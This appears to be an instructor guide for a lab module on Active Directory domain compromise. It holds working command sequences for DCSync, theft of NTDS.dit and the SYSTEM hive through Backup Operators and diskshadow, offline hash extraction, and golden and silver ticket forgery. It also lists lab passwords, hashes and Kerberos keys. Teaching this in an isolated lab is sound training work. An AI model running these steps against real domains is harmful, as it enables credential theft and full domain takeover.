---
id: M09-INSTRUCTOR
title: M09 Instructor Guide
type: instructor-guide
status: validated
version: "1.0.0"
owner: TCOD
audience: [cadre]
export: exclude
last_reviewed: 2026-09-22
tags: [active-directory, domain-compromise, instructor-delivery, lab-03, credential-material]
module: M09
duration_minutes: 180
concept_minutes: 60
demonstration_practice_minutes: 120
delivery_segments_minutes: [10, 15, 25, 10, 20, 30, 15, 25, 15, 10, 5]
poi_activities: [P1-M09-01, P1-M09-LAB]
reviewers:
  - technical-reviewer
  - instructional-reviewer
approved_by: TCOD
release_date: 2026-09-22
---

# M09 Instructor Guide

## Module Outcome

By the end of M09, students should be able to explain and evidence domain compromise without over-collecting or over-disclosing secrets. They must understand why DCSync, `NTDS.dit`, backup-mediated access, golden tickets, and silver tickets prove different aspects of identity-control-plane compromise, and they must stop after controlled validation.

## Required Environment State

Before class, confirm:

- LAB-03 is isolated and assigned to the cohort.
- `hermanos-dc` is online at the authoritative LAB-03 address and serves AD DS, DNS, Kerberos, SMB, and WinRM behavior required for M09.
- `lospollos.local` resolves from student attack hosts.
- Student Kali hosts have the required course-approved tooling staged.
- Time synchronization supports Kerberos validation.
- The M08 handoff is intact: `ehrmantraut` is effective on `hermanos-dc` as Backup Operators and Remote Management Users.
- No stale Kerberos tickets, hash files, extracted database material, or prior output are present in student workspaces unless intentionally used as fallback evidence.
- Cadre fallback output map is ready but not distributed as student content unless remediation requires it.

## Evidence Root

Students should create:

```bash
mkdir -p ~/labs/play-ground/m09/{dcsync,ntds,backup-operators,tickets,validation,notes,screenshots}
```

They should record evidence references, timestamps, source context, target context, identity context, result category, interpretation, and stop boundary. They should not paste raw credential dumps, complete hashes, key material, or reusable tickets into general notes.

## Delivery Sequence

### 0:00–0:10 — M08 handoff and operating boundary

Instructor actions:

1. Reconstruct the M08 ending state with the cohort.
2. Confirm that M09 starts from the `ehrmantraut` handoff and approved credential/material context.
3. State the M09 boundary: prove domain-compromise impact, preserve evidence, and stop.
4. Require students to prepare the M09 evidence root.

Expected student response:

- “M08 proved post-compromise credential and access outcomes. M09 evaluates domain-level credential material and identity-control-plane impact.”

Common misconception:

- Students may treat M09 as permission to continue broad post-exploitation. Correct immediately.

### 0:10–0:25 — Domain-compromise and Tier 0 model

Use the board or slide model:

```mermaid
flowchart TD
    A[Domain Compromise] --> B[Credential Material]

    B --> C1[DCSync]
    B --> C2[NTDS.dit]
    B --> C3[Backup Operators]

    C1 --> D[Identity Forgery]
    C2 --> D
    C3 --> D

    D --> E1[Golden Ticket]
    D --> E2[Silver Ticket]

    E1 --> F[Controlled Validation]
    E2 --> F

    F --> G[Evidence & Transition to M10]
```

Emphasize Tier 0:

- domain controllers;
- KRBTGT material;
- replication rights;
- Domain Admins and equivalent high-privilege groups;
- Backup Operators or backup-related rights effective over DC material;
- service accounts and machine accounts that own sensitive SPNs;
- systems and processes that can administer, back up, restore, or replicate AD.

Ask: “Why is backup-related access over DC material potentially domain-compromise relevant even when the account is not Domain Admin?”

Expected answer: backup rights may expose domain-controller database material and supporting artifacts that can reveal domain credential material.

### 0:25–0:50 — DCSync with Impacket

Frame DCSync as a replication-path technique. It asks the domain controller for replication data using rights that are normally reserved for domain controllers or identities granted equivalent replication rights.

Student execution block:

```text
impacket-secretsdump -outputfile ~/M09/lospollos_hashes -just-dc LOSPOLLOS/superlab_svc:"MYpassword123#"@10.10.10.10
```

Output review block:

```bash
ls

lospollos_hashes.ntds  lospollos_hashes.ntds.cleartext  lospollos_hashes.ntds.kerberos

```

Instructor checks:

- Student can identify the source identity.
- Student can identify the target DC.
- Student can distinguish NTLM hash output, Kerberos key output, and reversible-encryption cleartext category.
- Student records the output-file reference without copying broad raw secrets into notes.
- Student can explain why DCSync is a replication-path result.

Expected interpretation:

- “This proves that the used context could obtain domain credential material through AD replication behavior, not that the database file itself was copied.”

Troubleshooting cues:

- Access denied usually means insufficient replication rights or wrong credential context.
- Name-resolution failure belongs to LAB-03 DNS/time preflight.
- Empty output or missing files usually points to target, option, output-path, or rights mismatch.

### 0:50–1:00 — Mimikatz DCSync comparison

Instructor demonstration/reference only:

```powershell
PS C:\> .\mimikatz.exe

mimikatz # privilege::debug

mimikatz # lsadump::dcsync /domain:lospollos.local /user:lospollos\administrator
```

Teaching point:

- Do not teach a full Mimikatz operator workflow. Show that different tools can exercise similar replication-abuse concepts.
- Keep output interpretation focused on result categories and sensitive handling.

Ask: “What is the concept shared by the Impacket and Mimikatz demonstrations?”

Expected answer: abuse of replication-capable rights to obtain domain credential material.

### 1:00–1:20 — `NTDS.dit`, supporting artifacts, and comparison

`NTDS.dit` is the Active Directory database stored on a domain controller. For this module, students do not need to understand the internal database format in depth. The important point is that this database contains domain identity information and credential-related material for domain users, computers, and service accounts. If the database and its required supporting material are exposed, the impact can become domain-wide.

This path is different from DCSync. DCSync uses Active Directory replication behavior to request credential material through a protocol path. `NTDS.dit` exposure is a database-at-rest path: the operator obtains access to the domain database, or to a copy of it, and then processes that material offline.

Teach the distinction:

| DCSync | `NTDS.dit` exposure |
|---|---|
| Replication path | Database-at-rest path |
| Requests domain secrets through AD replication behavior | Obtains or processes the domain database or copy |
| Depends on replication-capable rights or equivalent privilege | Depends on access to DC storage, backup, snapshot, copied database, and supporting material |
| Teaches why replication rights are Tier 0 | Teaches why DC data and backups are Tier 0 |

Key sentence for students:

```text
NTDS.dit exposure requires the domain database plus the supporting material needed to process it.
```

Do not go into database internals. Keep the explanation operational and evidence-oriented.

### 1:20–1:50 — Backup Operators path with `ehrmantraut`

Introduce Backup Operators as a backup-mediated access path under `NTDS.dit`, not as a separate peer technique.

Required student execution starts from confirming privileges and context:

```bash
nxc ldap 10.10.10.10 -d lospollos.local -u w.white -p 'Password1' \
  --query "(sAMAccountName=ehrmantraut)" \
  "cn,sAMAccountName,distinguishedName"

nxc ldap 10.10.10.10 -d lospollos.local -u w.white -p 'Password1' \
  --query "(&(objectClass=group)(member=CN=ehrmantraut,CN=Users,DC=lospollos,DC=local))" \
  "cn,distinguishedName"
```

Prepared student file:

- `assets/exercise-files/m09-diskshadow-template.md`

Use it to reduce typo-driven failure. Students should not invent an alternate script.

Diskshadow script block:

```powershell
set verbose on
set metadata c:\\programdata\\meta.cab
set context clientaccessible
set context persistent
begin backup
add volume c: alias cddrive
create
expose %cddrive% z:
end backup
```

Creation block:

```bash
nano exploit.dsh

unix2dos exploit.dsh
```

Creating shadow copy with diskshadow:

```text
evil-winrm -i 10.10.10.10 -u ehrmantraut -p 'Password1@'

*Evil-WinRM* PS C:\Users\ehrmantraut\Documents>cd c:\programdata

*Evil-WinRM* PS C:\programdata> upload exploit.dsh

*Evil-WinRM* PS C:\programdata> diskshadow /s c:\\programdata\\exploit.dsh
```

Copy block:

```text
robocopy /b Z:\Windows\ntds . ntds.dit

Evil-WinRM* PS C:\programdata> reg save HKLM\SYSTEM C:\\programdata\\SYSTEM

Evil-WinRM* PS C:\programdata> dir
ntds.dit
SYSTEM
```

Transfer block:

```text
Evil-WinRM* PS C:\programdata> download ntds.dit
Evil-WinRM* PS C:\programdata> download system
```

Instructor checks:

- Student can identify `ehrmantraut` as the handoff account.
- Student can explain why Backup Operators is not identical to Domain Admin but still high-risk when effective over DC material.
- Student can identify `NTDS.dit` and SYSTEM/supporting material as a matched set for this learning purpose.
- Student records artifact paths, not raw secrets.

### 1:50–2:05 — Offline extraction and domain hash exposure

With `ntds.dit` and `SYSTEM` on our machine, we use Impacket to extract NTLM hashes for domain accounts, including Administrator.

Student execution block:

```
impacket-secretsdump -ntds ntds.dit -system system LOCAL
```

Controlled validation block:

```text
nxc smb 10.10.10.10 -d lospollos.local -u g.fring -H b131e5513600c31d670d59b99b4dbce0
```

Teaching point:

- The expected conclusion is not “the command worked.”
- The expected conclusion is that backup-related access to DC material can become a domain-compromise path when it exposes domain credential material.

Evidence must include:

- account context;
- group membership enabling the path;
- DC or backup artifact involved;
- output reference;
- sensitive-material handling method;
- interpretation.

### 2:05–2:30 — Golden ticket

Once credential material has been exposed, the next question is what that material allows an operator to do. In Active Directory, some secrets are valuable because they support Kerberos authentication. If those secrets are compromised, an attacker may be able to create tickets that appear valid to selected services or, in the most serious case, to the domain itself.

This section introduces identity forgery through golden and silver tickets. Students should understand these as proof-of-impact techniques, not as magic access. A forged ticket still depends on the right key material, the right domain or service context, and the right validation target. The important learning outcome is to distinguish what kind of identity is being forged, what scope that forged identity has, and what evidence proves the result.

Frame golden ticket as domain-trust compromise through KRBTGT material. It proves more than password reuse because it abuses the domain Kerberos trust model.

Required inputs:

- domain name;
- domain SID;
- username to impersonate;
- KRBTGT material.

Linux primary path:

```bash
impacket-lookupsid lospollos.local/w.white:Password1@hermanos-dc.lospollos.local -domain-sids
```

```text
Domain SID is: S-1-5-21-2146669661-3929778639-2536249391
```

From your DCSync/NTDS dump, extract the **AES256 key** for `krbtgt` (preferred over NT hash):

>[!note.] 
Modern Active Directory environments often enforce AES. Using only the NT hash (`-nthash`) can result in ticket rejection (e.g., `KDC_ERR_TGT_REVOKED`).

```text
krbtgt:aes256-cts-hmac-sha1-96:9ad9c539ee5868efdf5753b90ecbb15cd5c402b517a1db6bbe3f53ed9a96ebee
```

```bash
impacket-ticketer \
  -aesKey 9ad9c539ee5868efdf5753b90ecbb15cd5c402b517a1db6bbe3f53ed9a96ebee \
  -domain-sid S-1-5-21-2146669661-3929778639-2536249391 \
  -domain lospollos.local \
  -user-id 500 \
  -groups 512 \
  Administrator
```

**Breakdown:**

- `impacket-ticketer` — Tool used to forge Kerberos tickets
- `-aesKey <key>` — krbtgt AES256 key (preferred over NT hash)
- `-domain-sid <SID>` — Domain SID
- `-domain lospollos.local` — Target domain
- `-user-id 500` — RID for Administrator
- `-groups 512` — Domain Admins group
- `Administrator` — User to impersonate

This generates a Kerberos ticket file:
```text
Administrator.ccache
```

Load the Ticket
```bash
export KRB5CCNAME=Administrator.ccache
```

Optional validation
```text
klist
```
 
 Execute Remote Command via Kerberos
```text
impacket-psexec -k -no-pass -dc-ip 10.10.10.10 hermanos-dc.lospollos.local
```
- `-k` — Use Kerberos authentication
- `-no-pass` — Do not prompt for password (uses ticket)
- `-dc-ip` — Explicit domain controller (improves reliability)

Time synchronization note:

```bash
sudo ntpdate -u hermanos-dc.lospollos.local
```

Instructor checks:

- Student can state why AES material is preferred where the environment requires it.
- Student can identify ticket file context without sharing ticket contents.
- Student can distinguish ticket validation from continuing post-exploitation.
- Student stops after the approved proof action.

Windows tooling awareness:

- Rubeus, Mimikatz, and PowerView are mention-only or optional instructor comparison. They are not required student execution in M09.
#### Detection
This type of persistence is challenging to detect because Golden Tickets are valid TGTs. Windows event logs don’t distinguish between a legitimate TGT and a maliciously crafted Golden Ticket. Also, resetting the impersonated account’s password does not invalidate the ticket.

Golden tickets are usually created with a much longer lifespan than tickets have by default (Mimikatz makes golden tickets with a default lifespan of 10 years). Certain AD monitoring products can detect these long ticket lifespans as IoCs.

### 2:30–2:45 — Silver ticket comparison

In the Golden Ticket attack, we saw that we can impersonate any user in the domain if we ever come across `krbtgt` user’s password. That is because every TGT is encrypted and decrypted using a key that is derived from `krbtgt` user’s password. We can forge TGT tickets using this technique.

Now, in a Silver Ticket attack, if we ever come across the password (or hash) of an account that hosts any type of service, we can impersonate any user for this service because every time KDC creates TGS for a specific service, it will encrypt the ticket with the target service user account key, which is derived from its password, so if we can access the password, we can decrypt and encrypt tickets with the key, meaning we can also forge TGS tickets for this service.

Teach silver ticket as service-specific ticket forgery. Keep it narrower than golden-ticket practical depth unless cohort time allows optional execution.

Required inputs:

- domain name;
- domain SID;
- username to impersonate;
- service-account or machine-account key material;
- machine name hosting the service;
- SPN.

Approved context:

- Explain that the intended service context is CIFS/SMB on `hermanos-dc`.

**Domain SID**:
```text
S-1-5-21-2146669661-3929778639-2536249391
```
 
 **Machine account AES256 key (owns CIFS SPN)**
```text
HERMANOS-DC$:aes256-cts-hmac-sha1-96:214fb078e5e70a15999d3bb0292a6793f204b3b710ec7e027bc0cc060b99451a
```
**Target SPN**
```text
cifs/hermanos-dc.lospollos.local
```
`cifs` stands for **Common Internet File System**, which is the protocol used by **SMB (file sharing, remote admin, IPC, etc.)**.

In Kerberos terms:

- `cifs/hostname.domain` = **Service Principal Name (SPN)** for SMB access on that host
- Tools like:
    - `psexec`
    - `smbexec`
    → **use SMB**, therefore they require a **`cifs` ticket**

>[!warning] 
>The key **must belong to the account that owns the SPN**.  
> For SMB on a host, this is typically the **machine account (HOSTNAME$)**.

**Forge the Silver Ticket**
```bash
impacket-ticketer \
  -aesKey 214fb078e5e70a15999d3bb0292a6793f204b3b710ec7e027bc0cc060b99451a \
  -domain-sid S-1-5-21-2146669661-3929778639-2536249391 \
  -domain lospollos.local \
  -spn cifs/hermanos-dc.lospollos.local \
  -user-id 500 \
  -groups 512 \
  Administrator
```

Breakdown of Command

- `impacket-ticketer`  
    Tool used to forge Kerberos tickets (including Silver Tickets).
- `-aesKey <key>`  
    AES256 key of the **machine account (`HERMANOS-DC$`)**, used to sign the ticket.
- `-domain-sid <Domain SID>`  
    Ensures correct domain identity mapping.
- `-domain lospollos.local`  
    Kerberos realm.
- `-spn cifs/hermanos-dc.lospollos.local`  
    Target service (SMB).  
    Ticket is valid **only for this SPN**.
- `-user-id 500`  
    RID of Administrator.
- `-groups 512`  
    Embeds Domain Admin privileges.
- `Administrator`  
    User being impersonated.

**Load the Ticket**
```bash
export KRB5CCNAME=Administrator.ccache
```
Optional check
```text
klist
```

Expected explanation:

- Golden ticket proves domain-trust compromise through KRBTGT material.
- Silver ticket proves service-specific authentication abuse through the key that owns the target SPN.
- The key must match the SPN owner.

### 2:45–2:55 — Controlled Impact Validation

Default approved proof action:

```text
impacket-psexec -k -no-pass -dc-ip 10.10.10.10 hermanos-dc.lospollos.local
```

Remote command validation may be used only when the instructor explicitly authorizes the existing workflow.

Students record:

- validation objective;
- source host;
- identity context;
- target host/service;
- timestamp;
- command/output reference;
- sufficient-result statement;
- stop boundary.

Stop language:

```text
The proof is complete. Do not enumerate unrelated systems, pivot, persist, modify accounts, pull additional data, or continue into M10/M11 activity until directed.
```

### 2:55–3:00 — Evidence and M10 transition

Students complete the evidence table and M10 handoff note. Verify that sensitive values are masked or referenced through controlled file paths only.

M10 transition framing:

- M09 proved domain-compromise impact.
- M10 introduces additional AD attack paths that are not part of the main domain-compromise chain.
- M11 owns controlled pivoting, persistence awareness, cleanup, restoration, and final-state control.

## Method Classification

| Family | Classification | Delivery decision                                                          |
|---|---|---|
| Domain-compromise impact model | Required core | Teach before tools.                                                        |
| Tier 0 risk model | Required core | Tie directly to DC, KRBTGT, replication, backup, service-account material. |
| DCSync concept | Required core | Teach as replication-path compromise.                                      |
| DCSync with Impacket | Required core | Student execution.                                                         |
| Mimikatz DCSync | Required demonstration | Instructor demonstration/reference only.                                   |
| `NTDS.dit` model | Required core | Teach as database-at-rest compromise.                                      |
| SYSTEM/supporting artifacts | Required core | Teach as matched supporting material, not internals.                       |
| Backup Operators path | Required core | Student execution with `ehrmantraut`.                                      |
| Other `NTDS.dit` exposure paths | Reference only | Awareness table.                                                           |
| Domain hash exposure | Required core | Interpret impact, handle sensitive output.                                 |
| Golden ticket | Required core | Linux primary path, bounded validation.                                    |
| Windows golden-ticket tooling | Reference only | Optional instructor mention.                                               |
| Silver ticket | Required demonstration | Optional student expansion if time permits.                                |
| Controlled Impact Validation | Required core | SMB/CIFS validation and stop.                                              |
| Evidence and M10 handoff | Required core | Completion gate.                                                           |
| AD CS, pivoting, Ligolo/proxychains, persistence, evasion | Excluded | Owned elsewhere or out of scope.                                           |

## Cadre Fallback Strategy

Use fallback only to protect learning when the lab state drifts. Do not use fallback as a shortcut when the lab is functional.

Fallback triggers:

- M08 did not preserve `ehrmantraut` state.
- Backup Operators membership is missing or ineffective.
- Kerberos time synchronization prevents ticket validation.
- Required tools are not staged or fail unexpectedly.
- Domain controller services are unhealthy.
- Student workspace contains stale tickets or old extracted files.
- An approved output category is needed to continue concept instruction while live execution is repaired.

Fallback controls:

- Use `assets/demonstrations/m09-fallback-output-map.md` only from the cadre repository.
- Do not disclose raw secrets through fallback.
- Record the fallback use in the instructor delivery notes.
- Return to live lab execution as soon as feasible.

## Common Misconceptions to Correct

- “Domain compromise means the course objective is done.” Correct: it means evidence and boundaries matter more.
- “DCSync and `NTDS.dit` are the same thing.” Correct: one is a replication path; the other is database-at-rest exposure.
- “Backup Operators is low risk because it is not Domain Admin.” Correct: backup-related access to DC material can expose Tier 0 data.
- “The database file alone is always enough.” Correct: supporting material is often required for useful extraction.
- “Golden ticket is the same as pass-the-hash.” Correct: golden ticket abuses the Kerberos trust model through KRBTGT material.
- “Silver tickets work for any service.” Correct: the key must align with the service/SPN owner.
- “Validation means continue exploring.” Correct: validation means capture enough proof and stop.

## Readiness Decision

A student is complete when the instructor observes:

- correct M08 handoff understanding;
- safe sensitive-material handling;
- DCSync execution or approved fallback interpretation;
- `NTDS.dit` and supporting-artifact explanation;
- Backup Operators path execution or approved fallback interpretation;
- golden-ticket validation or approved controlled failure;
- silver-ticket comparison;
- controlled validation and stop;
- M10 handoff note.

Remediate immediately for unsafe secret handling, target-scope confusion, uncontrolled validation, or attempts to perform excluded M09 activity.
